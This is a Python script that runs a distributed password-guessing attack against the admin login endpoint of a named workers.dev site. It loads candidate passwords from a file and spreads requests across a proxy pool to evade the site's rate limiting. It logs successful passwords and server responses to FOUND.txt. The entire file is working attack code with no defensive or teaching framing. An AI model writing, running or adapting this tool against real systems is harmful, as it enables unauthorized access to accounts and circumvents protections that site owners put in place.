import asyncio, aiohttp, aiohttp_socks, sys, time, os, random, urllib.request
from aiohttp_socks import ProxyConnector
from collections import Counter

LOGIN = "https://cergif-skins.studentiknn.workers.dev/api/admin/login"
BUDGET = 8
WINDOW = 900.0
START = int(sys.argv[1]) if len(sys.argv) > 1 else 0
COUNT = int(sys.argv[2]) if len(sys.argv) > 2 else 20000
SHARD = int(sys.argv[3]) if len(sys.argv) > 3 else 0
DEADLINE = time.time() + 25 * 60

print("egress:", urllib.request.urlopen("https://api.ipify.org", timeout=15).read().decode(), flush=True)

cands = []
with open("cands.txt", encoding="utf-8", errors="replace") as f:
    for l in f:
        cands.append(l.strip())
print("cands", len(cands), flush=True)

pool = []
if os.path.exists("proxies.txt"):
    for l in open("proxies.txt", encoding="utf-8", errors="replace"):
        l = l.strip()
        if not l:
            continue
        p = l.split("\t")[0]
        if "://" not in p:
            p = "http://" + p
        pool.append(p)
pool = list(dict.fromkeys(pool))
print("pool", len(pool), flush=True)


def conn_for(p):
    if p.startswith("socks"):
        u = p if p.startswith("socks5") else "socks5://" + p.split("://")[-1]
        return ProxyConnector.from_url(u, rdns=True)
    return aiohttp.TCPConnector(limit=3, ttl_dns_cache=900, enable_cleanup_closed=True)


class B:
    __slots__ = ("p", "sess", "tok", "reset")

    def __init__(self, p):
        self.p = p
        self.sess = None
        self.tok = BUDGET
        self.reset = 0.0


buckets = [B(p) for p in pool]
# own IP as a bucket too
own = B("DIRECT")
own.sess = aiohttp.ClientSession(headers={"User-Agent": "Mozilla/5.0"},
                                 timeout=aiohttp.ClientTimeout(total=15))
buckets.append(own)

stats = Counter()
sent = 0
found = open("FOUND.txt", "a", encoding="utf-8")


async def ensure(b):
    if b.sess is None or b.sess.closed:
        b.sess = aiohttp.ClientSession(connector=conn_for(b.p),
                                       headers={"User-Agent": "Mozilla/5.0"},
                                       timeout=aiohttp.ClientTimeout(total=15))


async def one(b, pw):
    global sent
    try:
        await ensure(b)
        async with b.sess.post(LOGIN, json={"password": pw}) as r:
            body = await r.read()
            sent += 1
            if r.status == 429:
                b.tok = 0
                b.reset = time.time() + WINDOW
                stats[429] += 1
            elif r.status == 401:
                b.tok -= 1
                stats[401] += 1
            elif r.status == 200:
                stats[200] += 1
                found.write(pw + "\t" + body.decode("utf-8", "replace") + "\n")
                found.flush()
                print("*** FOUND", pw, body[:200], flush=True)
            else:
                stats[r.status] += 1
    except Exception as e:
        stats[type(e).__name__] += 1


async def pick():
    while True:
        now = time.time()
        ready = [b for b in buckets if b.tok > 0 and now >= b.reset]
        if ready:
            return random.choice(ready)
        await asyncio.sleep(0.3)


async def main():
    cur = START
    end = min(START + COUNT, len(cands))
    while time.time() < DEADLINE and cur < end:
        batch = cands[cur:cur + 300]
        cur += len(batch)
        tasks = []
        for pw in batch:
            b = await pick()
            tasks.append(one(b, pw))
        await asyncio.gather(*tasks)
        if sent % 3000 < 300:
            print(f"{round(time.time())} sent={sent} 401={stats[401]} 429={stats[429]} cur={cur}/{end}", flush=True)
    print("DONE sent=", sent, dict(stats), flush=True)

asyncio.run(main())
